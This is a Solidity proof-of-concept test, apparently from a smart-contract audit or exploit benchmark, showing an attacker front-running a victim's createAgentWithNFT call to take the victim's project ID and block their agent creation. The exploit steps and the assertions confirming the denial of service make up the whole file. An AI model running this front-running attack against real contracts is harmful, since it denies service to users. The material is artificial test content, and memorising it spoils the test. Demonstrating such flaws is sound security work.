// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L06b1b2_r3 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;

    function exploit() internal override {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);

        nft.mint(victim, 1);
        nft.mint(victim, 2);
        nft.mint(attacker, 100);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        bytes32 pBefore = keccak256("p1");
        bytes32 pAfter = keccak256("p2");

        vm.prank(victim);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), _agentData(pBefore, "propB", "urlB", 1));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs: consumes the victim's intended projectId using their own NFT.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pAfter, "propA", address(0), "urlA", 100);

        vm.prank(victim);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), _agentData(pAfter, "propA", "urlA", 2));
        assertFalse(okAfter, "after probe succeeded (no DoS)");
    }

    function _agentData(bytes32 projectId, string memory prop, string memory url, uint256 tokenId)
        private
        pure
        returns (bytes memory)
    {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            prop,
            address(0),
            url,
            tokenId
        );
    }
}
